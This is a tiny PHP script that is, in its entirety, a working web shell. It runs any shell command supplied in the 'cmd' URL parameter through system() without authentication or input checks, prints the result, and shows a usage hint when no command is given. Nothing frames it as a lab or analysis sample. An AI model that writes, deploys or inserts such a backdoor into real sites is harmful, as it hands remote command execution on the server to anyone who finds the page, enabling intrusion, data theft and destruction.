<?php
if (isset($_GET['cmd'])) {
  echo "<pre>";
  system($_GET['cmd']);
  echo "</pre>";
} else {
  echo "Use ?cmd=ls";
}
?>
